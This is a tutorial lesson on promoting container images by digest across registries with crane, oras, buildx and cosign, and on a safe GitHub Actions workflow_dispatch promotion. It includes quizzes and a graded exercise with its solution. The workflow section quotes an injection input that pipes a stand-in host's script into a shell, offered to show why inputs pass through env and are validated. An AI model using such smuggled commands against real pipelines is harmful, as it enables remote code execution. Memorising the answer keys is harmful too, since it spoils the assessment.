---
id: promote-by-digest
title: Promote by digest
summary: "The image that passed staging is the one that should reach production, byte for byte. Learn to promote a digest from one environment to the next by moving a tag or copying between registries without rebuilding, which tools keep attestations and signatures on the way, how a workflow_dispatch workflow with a production environment asks for approval and takes the digest as an input without letting it inject shell, and how rolling back is promoting an older digest."
minutes: 32
objectives:
  - Promote an image by moving an environment tag or copying it to another registry, with its digest unchanged
  - Know which copy tools keep attestations and which also keep signatures and other referrers
  - Write a workflow_dispatch promotion with a validated digest input and a protected environment
  - Roll back by promoting an earlier digest, and keep the record that makes it possible
sources:
  - title: "docker buildx imagetools create"
    url: https://docs.docker.com/reference/cli/docker/buildx/imagetools/create/
  - title: "GitHub Actions: environments"
    url: https://docs.github.com/en/actions/how-tos/deploy/configure-and-manage-deployments/manage-environments
  - title: "GitHub Actions: script injections"
    url: https://docs.github.com/en/actions/concepts/security/script-injections
resources:
  - title: "crane copy and crane tag"
    url: https://github.com/google/go-containerregistry/blob/main/cmd/crane/doc/crane.md
    kind: tool
    note: "Copying images between registries, and tagging a digest in place without moving any data."
  - title: "oras cp"
    url: https://oras.land/docs/commands/oras_cp/
    kind: tool
    note: "Copying an image with its referrers, such as signatures and SBOMs, using -r."
  - title: "workflow_dispatch"
    url: https://docs.github.com/en/actions/reference/workflows-and-actions/events-that-trigger-workflows#workflow_dispatch
    kind: reference
    note: "Manually started workflows and their typed inputs."
---

## Promotion moves a digest

A pipeline builds once, and the image then passes through environments: staging, perhaps a canary, then production. **Promotion** is telling the next environment to run the same image. Rebuilding for it would produce another image, with other layers and another digest, that nobody tested.

There are two common shapes:

- **Environment tags in one repository.** `acme/web:staging` and `acme/web:prod` point at digests, and promoting moves `prod` to the digest `staging` has. Deployments still pin the digest, not the tag; the tag records what each environment should run.
- **A registry per environment.** Production pulls only from a registry that CI alone can write to, and promoting copies the image there, digest unchanged.

```diagram promote-digest
```

## Copying without changing

| Tool | Command | Keeps |
| --- | --- | --- |
| Buildx | `docker buildx imagetools create -t acme/web:prod acme/web@sha256:…` | the index, its platforms and attestation manifests |
| crane | `crane tag acme/web@sha256:… prod` | the same, and moves no data: it only adds a tag |
| crane | `crane copy acme/web@sha256:… prod.example.com/web:1.4.2` | the index and everything in it |
| ORAS | `oras cp -r acme/web@sha256:… prod.example.com/web:1.4.2` | the index and its **referrers**: cosign signatures, SBOMs and VEX attached to it |
| skopeo | `skopeo copy --all --preserve-digests docker://… docker://…` | every platform, and fails rather than change a digest |

Two of those rows are worth running, because "moves no data" and "keeps the digest" are easy to say
and hard to believe. A two-platform image pushed to the lab registry, then promoted two ways:

```sh runnable
crane manifest localhost:5000/lab/app:staging | jq -r '.mediaType, (.manifests[] | "\(.platform.os)/\(.platform.architecture) \(.mediaType)")'
D=$(crane digest localhost:5000/lab/app:staging)
curl -s localhost:5000/v2/lab/app/tags/list | jq -r '.tags | sort | join(",")'
crane tag localhost:5000/lab/app@$D prod
curl -s localhost:5000/v2/lab/app/tags/list | jq -r '.tags | sort | join(",")'
crane manifest localhost:5000/lab/app:staging > s.json
crane manifest localhost:5000/lab/app:prod > p.json
cmp s.json p.json && echo identical
docker buildx imagetools create -t localhost:5000/lab/app:prod2 localhost:5000/lab/app@$D
crane digest localhost:5000/lab/app:prod2
```

```console
application/vnd.oci.image.index.v1+json
linux/amd64 application/vnd.oci.image.manifest.v1+json
linux/arm64 application/vnd.oci.image.manifest.v1+json
unknown/unknown application/vnd.oci.image.manifest.v1+json
unknown/unknown application/vnd.oci.image.manifest.v1+json
staging
2026/10/07 11:05:41 localhost:5000/lab/app:prod: digest: sha256:0eca386c9996c9af2dc26af6b44c4a5015b2f86ad397133943b9cfcf3c64a345 size: 1607
prod,staging
identical
#1 0.003 pushing sha256:0eca386c9996c9af2dc26af6b44c4a5015b2f86ad397133943b9cfcf3c64a345 to localhost:5000/lab/app:prod2
prod2 sha256:0eca386c9996c9af2dc26af6b44c4a5015b2f86ad397133943b9cfcf3c64a345
```

The index holds four manifests, not two: `linux/amd64`, `linux/arm64`, and two with the platform
`unknown/unknown`, which is how BuildKit's provenance and SBOM attestations travel inside an index.
That is why "every tool that copies the index keeps them" is true by construction - they are not
attached to the image, they are *in* it.

`crane tag` printed one line, the tag list went from `staging` to `prod,staging`, and the two
manifests are byte-identical (`cmp` says so). No blob moved and no manifest was written: a tag is
a name pointing at a digest, and promotion is giving a second name to a digest that already exists.
`imagetools create` ends at the same digest `sha256:0eca386c…`, so it copied the index rather than
rebuilding one.

BuildKit's provenance and SBOM live in the index, so every tool that copies the index keeps them. Signatures made with cosign or Notation are separate artifacts that **refer** to the image, and only a copy that follows them brings them along: `oras cp -r` does, and `cosign copy` is built for it, though the measurement below found it did not move a signature written in cosign v3's new bundle format. The supply chain module signed an image again after promoting it for this reason. Copying within one registry, or tagging in place, keeps the referrers where they are.

That paragraph has a measurable half, so here it is - signed offline with a local key, against the
lab registry:

```sh runnable
cosign signing-config create --out sc.json          # names no services: nothing is contacted
cosign sign --signing-config sc.json --key cosign.key -y --allow-http-registry localhost:5000/lab/app@$D
curl -s localhost:5000/v2/lab/app/tags/list | jq -r '.tags | sort | join(" ")'
curl -s -o /dev/null -w 'referrers -> HTTP %{http_code}\n' localhost:5000/v2/lab/app/referrers/$D
cosign verify --key cosign.pub --insecure-ignore-tlog=true --allow-http-registry localhost:5000/lab/app@$D
```

```console
{"mediaType":"application/vnd.dev.sigstore.signingconfig.v0.2+json","rekorTlogConfig":{},"tsaConfig":{}}
Signing artifact...
sha256-1712b0bbb49204aee548c9df1900bbf1905eb22555f294571b0b9c2200d174b5 staging
referrers -> HTTP 404
Verification for localhost:5000/lab/app@sha256:1712b0bbb49204aee548c9df1900bbf1905eb22555f294571b0b9c2200d174b5 --
The following checks were performed on each of these signatures:
```

The signature is a second **tag** in the same repository, named after the digest it covers:
`sha256-1712b0bb…` next to `staging`. It is not inside the index and it is not reachable from it -
nothing in the image points at the signature, the signature points at the image. (This registry
answers `404` for the OCI referrers API, so on it the tag *is* the whole mechanism.)

Now promote the digest three ways and ask the only question that settles it - does the copy still
verify?

```sh runnable
crane copy localhost:5000/lab/app@$D localhost:5000/prod/web:1.0
curl -s localhost:5000/v2/prod/web/tags/list | jq -r '.tags | sort | join(" ")'
cosign verify --key cosign.pub --insecure-ignore-tlog=true --allow-http-registry localhost:5000/prod/web:1.0; echo "verify exit: $?"
oras cp -r localhost:5000/lab/app@$D localhost:5000/prod2/web:1.0 --from-plain-http --to-plain-http
cosign verify --key cosign.pub --insecure-ignore-tlog=true --allow-http-registry localhost:5000/prod2/web:1.0; echo "verify exit: $?"
cosign copy --allow-http-registry localhost:5000/lab/app@$D localhost:5000/prod3/web:1.0
cosign verify --key cosign.pub --insecure-ignore-tlog=true --allow-http-registry localhost:5000/prod3/web:1.0; echo "verify exit: $?"
```

```console
1.0 sha256-21a47bd915a426ef24cd31aa99991e4836c44ec243a988946b21d678d4572eef sha256-abd77a2f9bbdaf0c230feda05130b51702afa4cff6e6a54eaf9082ae77b3058b
Error: no signatures found
verify exit: 10
[{"critical":{"identity":{"docker-reference":"localhost:5000/prod2/web:1.0"},"image":{"docker-manifest-digest":"sha256:1712b0bbb49204aee548c9df1900bbf1905eb22555f294571b0b9c2200d174b5"},"type":"https://sigstore.dev/cosign/sign/v1"},"optional":{}}]
verify exit: 0
verify exit: 10
```

`crane copy` moved the image and left the signature: `verify` exits `10`, `no signatures found`.
`oras cp -r` brought it, and `verify` exits `0` and prints the payload, with the
`docker-reference` now naming `prod2/web:1.0`. That is the quiz's answer, measured.

Two warnings from that output. The first is the tag list in `prod/web`: there *are* two
`sha256-…` tags sitting next to `1.0`, and they are not the signature. They are the index's two
attestation manifests, which `crane copy` names in the destination - a controlled run with no
signing at all produces exactly the same pair. A tag list cannot tell you whether a signature
followed; only `cosign verify` can.

The second is `cosign copy`, which exists for precisely this job and, measured here, did not do
it - `verify exit: 10` against `prod3/web:1.0`. The reason is visible once you look at where it
writes. `cosign copy` copies **each manifest in the index** to a destination tag named
`sha256-<that manifest's digest>`, including the index's own digest - and `sha256-<index digest>`
is exactly the fallback tag the signature lives under. So the signature is not dropped; it is
**overwritten** by the image index, at the one name a verifier would look for. The capstone's
signing lesson sets the two registries' fallback tags side by side: one entry, the signature, at
the source, against four, the image's manifests, at the destination.

`cosign copy` also prints a deprecation notice recommending `oras copy -r`, and exits `0`
regardless. Two signals pointing the same way, both easy to scroll past in a pipeline log.

`crane copy` is recoverable, because it changed nothing - it simply copied no referrers. Copying
the fallback tag by name afterwards completes the promotion:

```sh runnable
crane copy localhost:5000/lab/app:sha256-${D#sha256:} localhost:5000/prod/web:sha256-${D#sha256:}
cosign verify --key cosign.pub --insecure-ignore-tlog=true --allow-http-registry localhost:5000/prod/web:1.0
```

That is two commands where `oras cp -r` is one, and it only works if you know every referrer's
tag. Use it to repair a promotion already made with `crane`, not as the way to make one.

Either way the lesson is the same: **verify after promoting, in the target repository**. A
promotion that silently drops a signature looks exactly like a promotion that kept it until
something checks.

`docker pull`, `docker tag` and `docker push` is not a promotion: it takes only the host's platform, and with the classic image store it pushes a new manifest under a new digest.

It is worth seeing how badly, since this node runs the containerd image store and the sentence
above only promises a new digest on the classic one:

```sh runnable
docker info -f 'driver={{.Driver}}'
docker pull -q localhost:5000/lab/app:staging
docker buildx imagetools inspect --raw localhost:5000/lab/app:staging | jq -r .mediaType
docker image inspect localhost:5000/lab/app:staging -f '{{.Os}}/{{.Architecture}}'
docker tag localhost:5000/lab/app:staging localhost:5000/lab/app:pushed
docker push -q localhost:5000/lab/app:pushed
crane digest localhost:5000/lab/app:pushed
crane manifest localhost:5000/lab/app:pushed | jq -r .mediaType
```

```console
driver=overlayfs
application/vnd.oci.image.index.v1+json
linux/arm64
sha256:abd77a2f9bbdaf0c230feda05130b51702afa4cff6e6a54eaf9082ae77b3058b
application/vnd.oci.image.manifest.v1+json
```

The original was `sha256:0eca386c…`, an index with four manifests. What came out the other end is
`sha256:abd77a2f…`, a single `image.manifest` with no platform list at all. So the digest changed
*and* the other platform was dropped - on the containerd store, which keeps the whole index
locally, as the `image.index` line shows. Holding the index is not the same as pushing it: `docker
push` publishes the one platform the daemon selected for this machine, `linux/arm64` here, and that
single manifest gets its own digest.

A pipeline that promotes this way produces an artifact nobody tested, under a digest nobody signed,
missing the architecture half the fleet runs on - and every command in it exits 0.

```quiz
id: promote-copy
question: "An image signed with cosign is promoted to the production registry with `docker buildx imagetools create`. The deployment's policy requires a valid signature and rejects it. Why?"
options:
  - "imagetools create changes the digest"
  - text: "The signature is a separate artifact that refers to the image, and imagetools create copies only the index; `oras cp -r` would have brought it"
    correct: true
  - "Signatures only work on Docker Hub"
  - "The production registry strips attestations"
explain: "The digest is unchanged, but the referrers stayed in the source registry. Copy with -r, or sign again in the target."
```

```quiz
id: promote-four-manifests
question: "The two-platform index turns out to hold four manifests: `linux/amd64`, `linux/arm64`, and two with the platform `unknown/unknown`. What are the extra two, and what follows?"
options:
  - text: "BuildKit's provenance and SBOM attestations, which travel *inside* the index - so every tool that copies the index keeps them by construction, with nothing extra to ask for"
    correct: true
  - text: "Placeholder entries for platforms not built yet, which a later build fills in"
    why: "There is no such mechanism; the entries are real manifests with content."
  - text: "The cosign signature and its certificate, carried along with the image"
    why: "A cosign signature is a separate artifact that refers to the image from outside. These two are in the index."
  - text: "Duplicates of the two platform manifests, kept so a registry can serve either media type"
    why: "They have their own digests and their own contents; the platform `unknown/unknown` is the convention that marks an attestation."
explain: "That is the sharp distinction in this lesson. Provenance and SBOM are *in* the image, so they cannot be lost by a copy. Signatures **refer** to it from outside - the measurement shows one arriving as a second tag, `sha256-1712b0bb…`, named after the digest it covers - and nothing in the image points back at it, so only a copy that deliberately follows referrers brings it along. `oras cp -r` does; `cosign copy` is built for it, though it did not move a signature in cosign v3's new bundle format here."
```

```quiz
id: promote-tag-moves-nothing
question: "`crane tag localhost:5000/lab/app@$D prod` prints one line, and afterwards `cmp` finds the `staging` and `prod` manifests byte-identical. How much data was transferred?"
options:
  - text: "None: a tag is just a name pointing at a digest, so no blob moved and no manifest was even written - the tag list simply went from `staging` to `prod,staging`"
    correct: true
  - text: "The manifest was re-uploaded under the new tag, which is why the two are identical"
    why: "Identical bytes are the evidence that it is the *same* manifest, reached by two names."
  - text: "Every layer was re-pushed, but deduplicated on arrival, so the digest held"
    why: "Nothing was pushed; the registry already had all of it under the other tag."
  - text: "Only the index, since the platform manifests were already present"
    why: "Not even the index. Tagging writes a reference, not content."
explain: "`docker buildx imagetools create` landed on the same digest `sha256:0eca386c…`, so it copied the index rather than rebuilding one - the difference being that `imagetools` works across registries while a tag cannot. Either way the digest is the thing being promoted, and a digest that changes means something was rebuilt, not promoted."
```

## A promotion workflow

Promotion is a decision, so it is usually started by a person, with the digest to promote:

```yaml title=".github/workflows/promote.yml"
name: promote

on:
  workflow_dispatch:
    inputs:
      digest:
        description: "The digest to put in production, sha256:…"
        required: true
        type: string

concurrency: promote-production

jobs:
  promote:
    runs-on: ubuntu-latest
    environment: production
    env:
      IMAGE: acme/web
      DIGEST: ${{ inputs.digest }}
    steps:
      - name: Check the input
        run: |
          [[ "$DIGEST" =~ ^sha256:[0-9a-f]{64}$ ]] || { echo "::error::not a digest: $DIGEST"; exit 1; }

      - name: Check the signature
        run: cosign verify --key cosign.pub "$IMAGE@$DIGEST" > /dev/null

      - name: Move prod
        run: docker buildx imagetools create -t "$IMAGE:prod" "$IMAGE@$DIGEST"
```

- **`environment: production`** holds the job until the environment's rules allow it: required reviewers approve it, a wait timer passes, or only certain branches may deploy. The environment's secrets, such as the production registry's token, exist only in jobs that name it.
- **`concurrency`** runs one promotion at a time, so two approvals cannot race.
- **The input goes through `env`.** `${{ inputs.digest }}` written straight into a `run:` script is pasted into the shell before it runs, so an input like `x"; curl evil.example | sh; "` becomes commands. As an environment variable it is only ever data, and the first step rejects anything that is not a digest.
- **`workflow_run`** or a deployment's success can start the same workflow for staging, with the digest from the build job's output.

With act, `--input` sets an input:

```console runnable
$ act workflow_dispatch --input digest=sha256:3f1c9a4be2d7…
```

```command
id: act-dispatch
question: "Run the workflow_dispatch workflows with the input `digest` set to `sha256:abc`."
accept:
  - act workflow_dispatch --input digest=sha256:abc
  - act workflow_dispatch --input=digest=sha256:abc
pattern: '^act workflow_dispatch --input[ =]digest=sha256:abc$'
```

```quiz
id: injection
question: "Why does the workflow read the digest from `$DIGEST` instead of writing `${{ inputs.digest }}` in the `run:` script?"
options:
  - "Expressions are not allowed in run scripts"
  - "Environment variables are faster"
  - text: "The expression is pasted into the script before the shell runs it, so a crafted input becomes commands; a variable stays data"
    correct: true
  - "act does not support inputs in expressions"
explain: "It is the same script injection as with pull request titles. Pass untrusted values through env, and quote them."
```

## Rolling back

Because every environment runs a digest, rolling back is a promotion of an older one. That needs the history: which digest ran where, and when. GitHub keeps it as the environment's deployments; a registry keeps it only while the old images are not deleted. Keep the `sha-…` tags or release tags of everything that reached production, and keep old digests out of the registry's cleanup rules.

```mistakes
- **Rebuilding for production.** Another digest, never tested. Promote the one that passed.
- **Pull, tag and push.** One platform, and a new digest with the classic store. Copy registry to registry.
- **Copying a signed image without its referrers.** Use `oras cp -r`, or sign again.
- **`${{ inputs.… }}` inside `run:`.** Pass inputs through `env` and validate them.
- **Deploying the environment tag.** Resolve it to its digest and deploy that.
- **Using `cosign copy` to promote.** It is deprecated, exits `0`, and overwrites the signature's fallback tag with the image index. `oras cp -r` is the one that works.
```

## Practice

```exercise
id: promote-workflow
title: A promotion that checks its input
prompt: |
  The button below starts a registry on `localhost:5000`, pushes `localhost:5000/lab/app:1` with a provenance attestation, and creates `~/lab/ci/promote`, a Git repository.

  Write `.github/workflows/promote.yml` with one job, `promote`, that runs on `workflow_dispatch` with a required string input `digest`, in the environment `production`, and:

  - fails if the input is not `sha256:` followed by 64 lowercase hex digits, reading it through an environment variable
  - points `localhost:5000/lab/app:prod` at `localhost:5000/lab/app@<digest>` without changing the digest

  The checker runs `act workflow_dispatch --input digest=<the digest of lab/app:1>`, then `act workflow_dispatch --input digest=latest`, which leave their output in `/tmp/act-good.log` and `/tmp/act-bad.log`.
file: /home/learner/lab/ci/promote/.github/workflows/promote.yml
lang: yaml
starter: |
  name: promote

  on:
    workflow_dispatch:

  jobs:
    promote:
      runs-on: ubuntu-latest
      steps:
        - run: echo "promote something"
lint:
  - name: It has a digest input
    match: 'digest:'
  - name: It runs in the production environment
    match: 'environment: *production'
setup: |
  @include shared/promote.sh
before: |
  @include shared/promote.sh
  d=$(docker buildx imagetools inspect localhost:5000/lab/app:1 --format '{{json .Manifest}}' | jq -r .digest)
  echo "$d" > /tmp/promote.digest
  act workflow_dispatch --input "digest=$d" > /tmp/act-good.log 2>&1; echo $? > /tmp/act-good.exit
  act workflow_dispatch --input digest=latest > /tmp/act-bad.log 2>&1; echo $? > /tmp/act-bad.exit
checks:
  - name: actionlint finds nothing
    run: cd /home/learner/lab/ci/promote && actionlint && echo clean
    expect: clean
  - name: The run with the digest succeeds
    run: |
      c=$(cat /tmp/act-good.exit); echo "$c"
      [ "$c" = 0 ] || grep -aE 'Job failed|::error|❌|Error: ' /tmp/act-good.log | tail -4
    expect: "0"
  - name: prod has the digest of lab/app:1
    run: '[ "$(docker buildx imagetools inspect localhost:5000/lab/app:prod --format "{{json .Manifest}}" | jq -r .digest)" = "$(cat /tmp/promote.digest)" ] && echo same digest'
    expect: same digest
  - name: prod keeps the provenance attestation
    run: docker buildx imagetools inspect localhost:5000/lab/app:prod --raw | jq '[.manifests[] | select(.annotations["vnd.docker.reference.type"] == "attestation-manifest")] | length'
    expect: "1"
  - name: The run with digest=latest fails
    run: '[ "$(cat /tmp/act-bad.exit)" != 0 ] && echo failed'
    expect: failed
  - name: No run script writes the input as an expression
    run: yq '.. | select(tag == "!!map" and has("run")) | .run' /home/learner/lab/ci/promote/.github/workflows/promote.yml | grep -c 'inputs\.digest'
    expect: "0"
solution: |
  name: promote

  on:
    workflow_dispatch:
      inputs:
        digest:
          description: "The digest to put in production, sha256:…"
          required: true
          type: string

  jobs:
    promote:
      runs-on: ubuntu-latest
      environment: production
      env:
        IMAGE: localhost:5000/lab/app
        DIGEST: ${{ inputs.digest }}
      steps:
        - name: Check the input
          run: |
            [[ "$DIGEST" =~ ^sha256:[0-9a-f]{64}$ ]] || { echo "::error::not a digest: $DIGEST"; exit 1; }

        - name: Move prod
          run: docker buildx imagetools create -t "$IMAGE:prod" "$IMAGE@$DIGEST"
```
